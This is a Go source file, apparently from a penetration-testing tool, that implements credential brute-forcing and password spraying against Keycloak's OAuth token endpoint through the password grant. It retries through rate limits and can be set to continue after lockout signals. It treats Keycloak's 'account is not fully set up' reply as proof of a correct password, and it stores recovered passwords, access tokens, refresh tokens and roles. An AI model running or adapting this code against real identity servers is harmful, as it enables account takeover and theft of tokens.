package brute

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"log/slog"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"time"

	"github.com/hakanyavuz/keyclohack/internal/config"
	"github.com/hakanyavuz/keyclohack/internal/httpclient"
	"github.com/hakanyavuz/keyclohack/internal/module"
	"github.com/hakanyavuz/keyclohack/internal/progress"
)

// Non-destructive safety tunables. Every retry is bounded and every wait is
// context aware so the engine can cancel a run at any time.
const (
	maxTransportRetries  = 2
	maxServerRetries     = 2
	maxRateLimitRetries  = 2
	maxConsecutiveErrors = 3
	maxRateLimitWait     = 5 * time.Second
	retryBackoffBase     = 100 * time.Millisecond
	retryBackoffMax      = 2 * time.Second

	// enumCanaryPassword is a deliberately invalid password used for username
	// enumeration probes. It must never be a real credential.
	enumCanaryPassword = "keyclohack-enum-canary-9d3f2c"
)

var errConsecutiveFailures = errors.New("brute: too many consecutive request failures")

// tokenResponse is the OAuth 2.0 token endpoint response, for both success and
// error payloads.
type tokenResponse struct {
	AccessToken      string `json:"access_token"`
	RefreshToken     string `json:"refresh_token"`
	TokenType        string `json:"token_type"`
	ExpiresIn        int    `json:"expires_in"`
	Error            string `json:"error"`
	ErrorDescription string `json:"error_description"`
}

// probeOutcome is the result of one credential probe, including transport
// failures and persistent rate limiting.
type probeOutcome struct {
	Response     *httpclient.Response
	Token        tokenResponse
	Status       int
	TransportErr error
	RateLimited  bool
}

// prober is the per-run state of the brute forcer.
type prober struct {
	ctx  context.Context
	tc   *module.Context
	opts config.BruteOptions
	res  *Result
	log  *slog.Logger

	mode     string
	tokenURL string
	realm    string
	clients  []string

	limiter     *bruteLimiter
	maxAttempts int
	attempts    int

	stop                bool
	consecutiveErrors   int
	invalidClients      int
	directGrantDisabled bool
	bulkFailures        int

	notesSeen     map[string]struct{}
	priorityPairs []credentialPair
	progress      *progress.Tracker
}

// probe performs one direct-grant request, including bounded retries for
// transport errors, HTTP 5xx and HTTP 429. It returns (nil, nil) when the
// attempt budget is exhausted, and an error only for context cancellation or a
// condition that makes continuing unsafe (repeated failures, endpoint missing).
func (p *prober) probe(clientID, username, password string) (*probeOutcome, error) {
	for attempt := 0; ; attempt++ {
		if err := p.ctx.Err(); err != nil {
			return nil, err
		}
		if p.maxAttempts > 0 && p.attempts >= p.maxAttempts {
			return nil, nil
		}
		if err := p.limiter.wait(p.ctx); err != nil {
			return nil, err
		}
		p.attempts++
		if p.progress != nil {
			if p.maxAttempts > 0 {
				p.progress.SetDetail("client=%s user=%s attempt=%d/%d remaining=%d",
					clientID, username, p.attempts, p.maxAttempts, p.maxAttempts-p.attempts)
			} else {
				p.progress.SetDetail("client=%s user=%s attempt=%d (no cap)",
					clientID, username, p.attempts)
			}
			p.progress.Advance(1)
		}

		form := url.Values{}
		form.Set("grant_type", "password")
		form.Set("client_id", clientID)
		form.Set("username", username)
		form.Set("password", password)
		form.Set("scope", "openid")

		resp, err := p.tc.HTTP.PostForm(p.ctx, p.tokenURL, form,
			httpclient.WithHeader("Accept", "application/json"))
		if err != nil {
			if ctxErr := p.ctx.Err(); ctxErr != nil {
				return nil, ctxErr
			}
			p.consecutiveErrors++
			p.note(fmt.Sprintf("request error: %v", err))
			if p.consecutiveErrors >= maxConsecutiveErrors {
				return nil, fmt.Errorf("%w: %v", errConsecutiveFailures, err)
			}
			if attempt < maxTransportRetries && p.hasBudget() {
				if serr := sleepCtx(p.ctx, retryBackoff(attempt)); serr != nil {
					return nil, serr
				}
				continue
			}
			return &probeOutcome{TransportErr: err}, nil
		}

		out := &probeOutcome{Response: resp, Status: resp.Status}
		if len(resp.Body) > 0 {
			// Best effort: several Keycloak/proxy error responses are not JSON.
			_ = json.Unmarshal(resp.Body, &out.Token)
		}

		if resp.Status < http.StatusInternalServerError {
			p.consecutiveErrors = 0
		} else {
			p.consecutiveErrors++
		}

		if resp.Status == http.StatusTooManyRequests {
			p.consecutiveErrors = 0
			wait, ok := retryAfter(resp)
			if !ok {
				wait = retryBackoff(attempt)
			}
			if attempt < maxRateLimitRetries && p.hasBudget() {
				p.note(fmt.Sprintf("token endpoint returned HTTP 429; honoring Retry-After/backoff (%s)", wait))
				if serr := sleepCtx(p.ctx, wait); serr != nil {
					return nil, serr
				}
				continue
			}
			out.RateLimited = true
			return out, nil
		}

		if resp.Status >= http.StatusInternalServerError {
			p.note(fmt.Sprintf("token endpoint returned HTTP %d", resp.Status))
			if p.consecutiveErrors >= maxConsecutiveErrors {
				return nil, fmt.Errorf("%w: last HTTP status %d", errConsecutiveFailures, resp.Status)
			}
			if attempt < maxServerRetries && p.hasBudget() {
				if serr := sleepCtx(p.ctx, retryBackoff(attempt)); serr != nil {
					return nil, serr
				}
				continue
			}
			return out, nil
		}

		return out, nil
	}
}

// interpretCredential turns a credential probe into control flow for the
// combo/spray loops and records findings/notes.
func (p *prober) interpretCredential(out *probeOutcome, client, username, password string) (action, error) {
	if out == nil {
		return actStopRun, nil
	}
	if out.RateLimited {
		p.res.RateLimited = true
		p.note("target is persistently rate limiting the token endpoint (HTTP 429); stopping brute force")
		return actStopRun, nil
	}
	if out.TransportErr != nil {
		// probe already retried; keep the scan moving but its error is in Notes.
		return actContinue, nil
	}
	if msg := lockoutMessage(out.Token, false); msg != "" {
		p.res.Locked = true
		p.note("account lockout/disabled signal from token endpoint: " + msg)
		if p.opts.StopOnLockout {
			p.note("stop_on_lockout is enabled; stopping brute force")
			return actStopRun, nil
		}
		p.note("stop_on_lockout is disabled; continuing after lockout signal")
	}
	if out.Status == http.StatusNotFound {
		return actStopRun, fmt.Errorf("brute: token endpoint %s returned HTTP 404 (not found)", p.tokenURL)
	}
	if out.Status == http.StatusMethodNotAllowed {
		return actStopRun, fmt.Errorf("brute: token endpoint %s rejected POST with HTTP 405", p.tokenURL)
	}
	if out.Token.AccessToken != "" && out.Status == http.StatusOK {
		p.recordSuccess(out, client, username, password)
		if p.opts.ContinueOnSuccess {
			return actContinue, nil
		}
		return actStopRun, nil
	}
	if out.Token.Error != "" {
		return p.handleOAuthError(out, client, username, password)
	}
	switch {
	case out.Status == http.StatusOK:
		p.note("token endpoint returned HTTP 200 without an access_token; ignoring")
	case out.Status == http.StatusBadRequest:
		p.note(fmt.Sprintf("HTTP 400 from token endpoint without an OAuth error code (client %q)", client))
	case out.Status == http.StatusUnauthorized:
		p.note(fmt.Sprintf("HTTP 401 from token endpoint (client %q); client authentication may be required, continuing", client))
	case out.Status == http.StatusForbidden:
		p.note(fmt.Sprintf("HTTP 403 from token endpoint (client %q); continuing", client))
	default:
		p.note(fmt.Sprintf("unexpected HTTP %d from token endpoint", out.Status))
	}
	return actContinue, nil
}

// handleOAuthError maps a structured token endpoint error to control flow.
func (p *prober) handleOAuthError(out *probeOutcome, client, username, password string) (action, error) {
	code := strings.ToLower(strings.TrimSpace(out.Token.Error))
	desc := strings.TrimSpace(out.Token.ErrorDescription)
	switch code {
	case "invalid_grant":
		// Keycloak verifies the password before enforcing pending required
		// actions. "Account is not fully set up" therefore proves the password
		// is correct even though no token is issued (matches KeySniper/keyclaw
		// required-action handling).
		if isPendingRequiredAction(desc) {
			p.recordPendingAction(out, client, username, password, desc)
			if p.opts.ContinueOnSuccess {
				return actContinue, nil
			}
			return actStopRun, nil
		}
		// Wrong credentials. This is the expected outcome for most attempts;
		// do not add a note per attempt to avoid noisy reports.
		p.bulkFailures++
		return actContinue, nil
	case "invalid_client":
		p.invalidClients++
		p.note(fmt.Sprintf("client %q was rejected by the token endpoint (invalid_client); skipping client", client))
		return actSkipClient, nil
	case "unsupported_grant_type":
		p.directGrantDisabled = true
		p.note(fmt.Sprintf("client %q: unsupported_grant_type (direct grant disabled); skipping client", client))
		return actSkipClient, nil
	case "unauthorized_client":
		if directGrantDisabledDescription(desc) {
			p.directGrantDisabled = true
			p.note(fmt.Sprintf("client %q does not allow the direct grant (%s); skipping client", client, desc))
			return actSkipClient, nil
		}
		p.note(fmt.Sprintf("client %q: unauthorized_client (%s); continuing", client, desc))
		return actContinue, nil
	case "invalid_scope":
		p.note(fmt.Sprintf("client %q rejected scope=openid (invalid_scope); continuing", client))
		return actContinue, nil
	case "":
		p.note(fmt.Sprintf("token endpoint returned HTTP %d without an OAuth error code", out.Status))
		return actContinue, nil
	default:
		p.note(fmt.Sprintf("token endpoint error %q for client %q: %s", code, client, desc))
		return actContinue, nil
	}
}

// recordSuccess stores the winning credential pair and builds the critical
// finding. The password is included on purpose: it is the deliverable.
func (p *prober) recordSuccess(out *probeOutcome, client, username, password string) {
	finding := newCredentialFinding(p.realm, client, username, password, p.tokenURL, out.Response)
	if p.res.Success {
		// Keep the first finding's stable ID; additional accounts need unique
		// IDs so the report deduplicator does not drop them.
		finding.ID = moduleID + "-" + safeFindingPart(p.realm) + "-" + safeFindingPart(username)
	}
	success := Success{
		Username:     username,
		Password:     password,
		ClientID:     client,
		Realm:        p.realm,
		AccessToken:  out.Token.AccessToken,
		RefreshToken: out.Token.RefreshToken,
		Roles:        rolesFromAccessToken(out.Token.AccessToken),
		Finding:      finding,
	}
	success.Role = roleFromRoles(success.Roles)
	p.res.Successes = append(p.res.Successes, success)
	p.res.Findings = append(p.res.Findings, finding)

	if !p.res.Success {
		p.res.Success = true
		p.res.Username = username
		p.res.Password = password
		p.res.ClientID = client
		p.res.Realm = p.realm
		p.res.AccessToken = out.Token.AccessToken
		p.res.RefreshToken = out.Token.RefreshToken
		p.res.Finding = finding
		p.note(fmt.Sprintf("valid credentials found: realm=%q client=%q username=%q password=%q",
			p.realm, client, username, password))
		return
	}
	p.note(fmt.Sprintf("additional valid credentials found: realm=%q client=%q username=%q password=%q",
		p.realm, client, username, password))
}

func safeFindingPart(value string) string {
	value = strings.ToLower(strings.TrimSpace(value))
	var b strings.Builder
	for _, r := range value {
		if (r >= 'a' && r <= 'z') || (r >= '0' && r <= '9') || r == '-' || r == '_' {
			b.WriteRune(r)
		} else {
			b.WriteByte('_')
		}
	}
	if b.Len() == 0 {
		return "unknown"
	}
	return b.String()
}

// lockoutMessage returns the matching lockout/disabled text, or "".
//
// In user-enum mode a per-user "account disabled" reply is a useful enumeration
// signal, so only global brute-force protection wording counts as a lockout
// there.
func lockoutMessage(tok tokenResponse, enumMode bool) string {
	text := strings.ToLower(strings.TrimSpace(tok.Error + " " + tok.ErrorDescription))
	if text == "" {
		return ""
	}
	keywords := []string{"temporarily disabled", "temporarily locked", "too many", "brute force", "brute-force", "locked"}
	if !enumMode {
		keywords = append(keywords, "account disabled", "account is disabled")
	}
	for _, kw := range keywords {
		if strings.Contains(text, kw) {
			if desc := strings.TrimSpace(tok.ErrorDescription); desc != "" {
				return desc
			}
			return strings.TrimSpace(tok.Error)
		}
	}
	return ""
}

// directGrantDisabledDescription reports whether an error description says the
// client is not allowed to use the resource owner password flow.
func directGrantDisabledDescription(desc string) bool {
	lower := strings.ToLower(desc)
	for _, marker := range []string{"direct access", "direct grant", "direct grants", "not allowed for direct"} {
		if strings.Contains(lower, marker) {
			return true
		}
	}
	return false
}

// retryAfter parses the Retry-After header (delta-seconds or HTTP-date),
// capping the wait at maxRateLimitWait.
func retryAfter(resp *httpclient.Response) (time.Duration, bool) {
	if resp == nil || resp.Header == nil {
		return 0, false
	}
	raw := strings.TrimSpace(resp.Header.Get("Retry-After"))
	if raw == "" {
		return 0, false
	}
	if secs, err := strconv.Atoi(raw); err == nil {
		if secs <= 0 {
			return 0, true
		}
		d := time.Duration(secs) * time.Second
		if d > maxRateLimitWait {
			d = maxRateLimitWait
		}
		return d, true
	}
	if when, err := http.ParseTime(raw); err == nil {
		d := time.Until(when)
		if d < 0 {
			d = 0
		}
		if d > maxRateLimitWait {
			d = maxRateLimitWait
		}
		return d, true
	}
	return 0, false
}

func retryBackoff(attempt int) time.Duration {
	d := retryBackoffBase * time.Duration(1<<uint(attempt))
	if d > retryBackoffMax {
		d = retryBackoffMax
	}
	return d
}

// isPendingRequiredAction reports the exact Keycloak signal that the password
// was correct but the account must complete a required action before it can
// obtain tokens.
func isPendingRequiredAction(desc string) bool {
	return strings.Contains(strings.ToLower(desc), "account is not fully set up")
}

func (p *prober) recordPendingAction(out *probeOutcome, client, username, password, desc string) {
	if p.res.Success {
		return
	}
	p.res.Success = true
	p.res.PendingAction = desc
	p.res.Username = username
	p.res.Password = password
	p.res.ClientID = client
	p.res.Realm = p.realm
	p.res.Finding = newPendingActionFinding(p.realm, client, username, password, p.tokenURL, desc, out.Response)
	p.note(fmt.Sprintf("valid credentials (pending required action) found: realm=%q client=%q username=%q password=%q action=%q",
		p.realm, client, username, password, desc))
}
